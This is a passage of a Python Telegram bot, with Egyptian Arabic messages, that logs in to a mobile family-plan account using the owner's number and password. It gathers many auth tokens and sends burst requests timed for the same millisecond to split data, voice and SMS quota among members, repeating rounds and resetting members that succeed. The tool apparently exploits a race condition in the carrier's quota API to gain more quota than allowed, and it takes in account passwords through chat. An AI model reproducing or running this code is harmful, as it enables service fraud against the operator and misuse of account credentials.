        if stop_event.is_set():
            return False

        log(f"⏳ انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية قبل إرجاع الرقم الناجح ({member})...")
        if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
            return False

        if not reset_single_member_111(owner, member, tokens, stop_event, log):
            return False

    return True


def refresh_owner_quota_for_round(owner, password, current_quota, tokens, stop_event, log):
    log("📊 استعلام نسبة الأونر قبل بدء عملية التقسيم (مع ترك 10م/10د/10ر)...")
    auth_token = tokens[0] if tokens else None
    updated_quota = get_owner_quota(owner, auth_token) if auth_token else None

    if not updated_quota and password:
        fresh = get_tokens(owner, password, target_count=1, log=log, stop_event=stop_event)
        if fresh:
            updated_quota = get_owner_quota(owner, fresh[0])

    if updated_quota:
        log(
            f"✅ تم تحديث نسبة الأونر (بعد ترك 10 كهامش أمان): "
            f"{updated_quota['mi']}م | {updated_quota['voice']}د | {updated_quota['sms']}ر"
        )
        return updated_quota

    log("⚠️ تعذر تحديث النسبة حالياً — سيتم استخدام النسبة الحالية.")
    return current_quota


# ==================== ENGINE ====================
def run_engine(owner, password, reset_first, view: LiveView, stop_event):
    owner = normalize_msisdn(owner)

    def log(m):
        view.log(m)

    view.set_status("🔍 جاري استعلام أرقام العيلة...")
    log("🔑 محاولة تسجيل دخول مبدئية للاستعلام...")
    initial_tokens = get_tokens(owner, password, target_count=1, log=log, stop_event=stop_event)

    if not initial_tokens:
        view.set_status("🛑 *فشل تسجيل الدخول*\nتأكد من الرقم والباسورد.")
        view.finalize("stopped")
        return

    log("📞 جاري جلب أرقام العيلة من السيرفر...")
    members = get_family_members(owner, initial_tokens[0])

    if stop_event.is_set():
        view.set_status("🛑 *تم الإيقاف*")
        view.finalize("stopped")
        return

    if not members:
        log("❌ لم يتم العثور على أي أعضاء نشطين في العيلة.")
        view.set_status("🛑 *توقف*: العيلة فاضية أو مش قادرين نجيب الأرقام.")
        view.finalize("stopped")
        return

    log(f"✅ تم العثور على {len(members)} أرقام نشطة: {', '.join(members)}")

    view.set_status("🔍 جاري جلب نسبة الأونر (سيتم ترك 10 كهامش أمان)...")
    log("📊 جاري جلب استهلاك الأونر...")
    owner_quota = get_owner_quota(owner, initial_tokens[0])
    if not owner_quota:
        log("❌ فشل جلب نسبة الأونر.")
        view.set_status("🛑 *توقف*: مش قادرين نجيب نسبة الأونر.")
        view.finalize("stopped")
        return

    log(f"✅ النسبة المتاحة للتقسيم (بعد خصم 10 كهامش أمان): {owner_quota['mi']}م | {owner_quota['voice']}د | {owner_quota['sms']}ر")

    target_tokens = len(members) * BURST_REQUESTS
    view.set_status(f"⏳ جاري تجميع {target_tokens} توكنات لـ {len(members)} أرقام...")
    log(f"🔑 بدء تجميع {target_tokens} توكنات (موبايل + ويب)...")

    tokens = get_tokens(owner, password, target_count=target_tokens, log=log, stop_event=stop_event, cycle_offset=1)

    if stop_event.is_set():
        view.set_status("🛑 *تم الإيقاف*")
        view.finalize("stopped")
        return

    if len(tokens) < target_tokens:
        log(f"⚠️ معانا {len(tokens)} توكن بس من أصل {target_tokens}!")

    log("✅ اكتمل تجميع التوكنات!")

    if reset_first:
        view.set_status("⚡ تنزيل نسبة الأعضاء إلى (1, 1, 0) في نفس الملي ثانية...")
        pre_reset = {"mi": "1", "voice": "1", "sms": "0"}
        if not reset_members_burst(owner, members, pre_reset, tokens, stop_event, log, label="تنزيل مبدئي"):
            view.set_status("🛑 *تم الإيقاف*")
            view.finalize("stopped")
            return

    round_no = 0
    rounds_with_current_tokens = 0

    while not stop_event.is_set():
        if rounds_with_current_tokens >= REFRESH_EVERY_ROUNDS:
            log(f"🔄 مضت {REFRESH_EVERY_ROUNDS} محاولات — جاري تجديد الـ {target_tokens} توكنات...")
            new_tokens = get_tokens(
                owner,
                password,
                target_count=target_tokens,
                log=log,
                stop_event=stop_event,
                cycle_offset=round_no * target_tokens,
            )
            if stop_event.is_set():
                view.set_status("🛑 *تم الإيقاف*")
                view.finalize("stopped")
                return
            if len(new_tokens) >= target_tokens:
                tokens = new_tokens
                rounds_with_current_tokens = 0
                log("✅ تم تجديد جميع التوكنات بنجاح!")

        round_no += 1
        rounds_with_current_tokens += 1

        total_reqs = len(members) * BURST_REQUESTS
        view.set_status(f"🚀 الجولة #{round_no} ({total_reqs} طلبات لـ {len(members)} أرقام)")
        log(f"▶️ بدء الجولة #{round_no}")

        owner_quota = refresh_owner_quota_for_round(owner, password, owner_quota, tokens, stop_event, log)
        if stop_event.is_set():
            break

        success_count, successes = launch_multi_requests(
            owner,
            members,
            owner_quota,
            tokens,
            requests_per_member=BURST_REQUESTS,
            stop_event=stop_event,
            log=log,
        )

        if stop_event.is_set():
            break

        success_members = list(dict.fromkeys(s["member"] for s in successes))

        if len(success_members) >= NEED_SUCCESS:
            log(f"🎯 تحقق المطلوب: نجح {len(success_members)} أرقام ({success_count}/{total_reqs} طلبات، المطلوب {NEED_SUCCESS} أرقام فأكثر).")
            log(f"🔄 جاري إرجاع نسب الأرقام الناجحة فقط ({len(success_members)} أرقام)...")
            smart_reset_sequence(owner, success_members, tokens, stop_event, log)

            log(f"⏳ انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية قبل بدء جولة جديدة...")
            if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
                break
            continue

        if len(success_members) == 1:
            single_member = success_members[0]
            log(f"1️⃣ نجح فرد واحد فقط ({single_member}) — انتظار {WAIT_SINGLE_SUCCESS} ثانية ثم إرجاعه إلى (1, 1, 1)...")
            view.set_status(f"⏳ انتظار {WAIT_SINGLE_SUCCESS} ثانية قبل إرجاع {single_member} لـ (1,1,1)")
            if not interruptible_sleep(WAIT_SINGLE_SUCCESS, stop_event):
                break

            reset_single_member_111(owner, single_member, tokens, stop_event, log)
            if stop_event.is_set():
                break

            log(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية بعد الإرجاع لـ (1, 1, 1) قبل بدء المحاولة التالية...")
            view.set_status(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية قبل الجولة #{round_no + 1}")
            if not interruptible_sleep(WAIT_AFTER_RESET_111, stop_event):
                break
            continue

        log(f"⚠️ لم ينجح أي رقم ({success_count}/{total_reqs}) — انتظار {WAIT_HALF_MINUTE} ثانية للمحاولة التالية...")
        view.set_status(f"⏳ انتظار {WAIT_HALF_MINUTE} ثانية قبل الجولة #{round_no + 1}")
        if not interruptible_sleep(WAIT_HALF_MINUTE, stop_event):
            break

    view.set_status("🛑 *تم الإيقاف*")
    view.finalize("stopped")


# ==================== BOT INTERFACE ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not can_use(uid):
        await update.message.reply_text(f"❌ مش مسموحلك.\n🆔 ID: `{uid}`", parse_mode=ParseMode.MARKDOWN)
        return
    await update.message.reply_text(
        "أهلاً 👋\n"
        "• /run — بدء التقسيم التلقائي للأرقام\n"
        "• /setquota — تنزيل أو تعديل كوتا رقم معين\n"
        "• /myid — عرض الـ ID بتاعك\n"
        "• /adduser <id> — إضافة مستخدم (أدمن)\n"
        "• /deluser <id> — حذف مستخدم (أدمن)\n"
        "• /users — عرض المستخدمين (أدمن)"
    )


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"🆔 ID بتاعك:\n`{update.effective_user.id}`", parse_mode=ParseMode.MARKDOWN)


async def adduser_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ الأمر ده للأدمن بس.")
        return
    if not context.args:
        await update.message.reply_text("استخدم: `/adduser 123456789`", parse_mode=ParseMode.MARKDOWN)
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ ID غير صالح.")
        return
    if uid not in ALLOWED_USERS:
        ALLOWED_USERS.append(uid)
        save_allowed()
    await update.message.reply_text(f"✅ تم تفعيل `{uid}`", parse_mode=ParseMode.MARKDOWN)


async def deluser_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ الأمر ده للأدمن بس.")
        return
    if not context.args:
        await update.message.reply_text("استخدم: `/deluser 123456789`", parse_mode=ParseMode.MARKDOWN)
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ ID غير صالح.")
        return
    if uid in ALLOWED_USERS and not is_admin(uid):
        ALLOWED_USERS.remove(uid)
        save_allowed()
    await update.message.reply_text(f"✅ تم حذف `{uid}`", parse_mode=ParseMode.MARKDOWN)


async def users_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ الأمر ده للأدمن بس.")
        return
    txt = "👥 *المستخدمين المسموح لهم:*\n" + "\n".join(f"• `{u}`" for u in ALLOWED_USERS)
    await update.message.reply_text(txt, parse_mode=ParseMode.MARKDOWN)


async def run_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        return ConversationHandler.END
    await update.message.reply_text("ابعتلي رقم الأونر:")
    return ASK_OWNER


async def got_owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id] = {"owner": normalize_msisdn(update.message.text.strip())}
    await update.message.reply_text("ابعتلي كلمة السر:")
    return ASK_PASSWORD


async def got_password(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["password"] = update.message.text.strip()
    try:
        await update.message.delete()
    except Exception:
        pass
    await update.message.reply_text(
        "✅ تم حفظ البيانات.\n\n"
        "هل تريد تنزيل نسبة الأعضاء إلى `(1م | 1د | 0ر)` قبل البدء؟",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=build_reset_choice_keyboard(),
    )
    return ASK_RESET_FIRST


def build_reset_choice_keyboard():
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("📉 نعم، نزّل لـ (1, 1, 0) الأول", callback_data="reset_yes"),
                InlineKeyboardButton("▶️ لا، ابدأ مباشرة", callback_data="reset_no"),
            ]
        ]
    )


async def got_reset_choice(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    reset_first = q.data == "reset_yes"

    uid = q.from_user.id
    prev_ev = ACTIVE_RUNS.get(uid)
    if prev_ev:
        prev_ev.set()

    data = USER_DATA.get(uid, {})
    stop_event = threading.Event()
    ACTIVE_RUNS[uid] = stop_event
    context.user_data["stop_event"] = stop_event
    loop = asyncio.get_running_loop()

    try:
        await q.message.edit_text(
            f"🚀 جاري التجهيز... (تنزيل النسبة أولاً: {'نعم' if reset_first else 'لا'})",
            reply_markup=build_stop_keyboard(),
        )
        msg = q.message
    except Exception:
        msg = await q.message.reply_text("🚀 جاري التجهيز...", reply_markup=build_stop_keyboard())

    view = LiveView(msg, loop, 20)
    view.set_header(
        f"👤 الأونر: `{data['owner']}`\n"
        f"🎯 الهدف: التقسيم التلقائي (سيتم ترك 10م/10د/10ر للأونر)"
    )
    view.set_status("⏳ جاري التنفيذ...")
    view.start()

    t = threading.Thread(
        target=run_engine,
        args=(
            data["owner"],
            data["password"],
            reset_first,
            view,
            stop_event,
        ),
        daemon=True,
    )
    t.start()

    return ConversationHandler.END


# ==================== SET QUOTA COMMAND ====================
async def set_quota_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        return ConversationHandler.END
    await update.message.reply_text("ابعتلي رقم الأونر:")
    return ASK_SQ_OWNER


async def sq_got_owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id] = {"sq_owner": normalize_msisdn(update.message.text.strip())}
    await update.message.reply_text("ابعتلي كلمة السر:")
    return ASK_SQ_PASS


async def sq_got_pass(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["sq_pass"] = update.message.text.strip()
    try:
        await update.message.delete()
    except Exception:
        pass
    await update.message.reply_text("ابعتلي رقم الفرد اللي عايز تعدل كوتته:")
    return ASK_SQ_MEMBER


async def sq_got_member(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["sq_member"] = normalize_msisdn(update.message.text.s
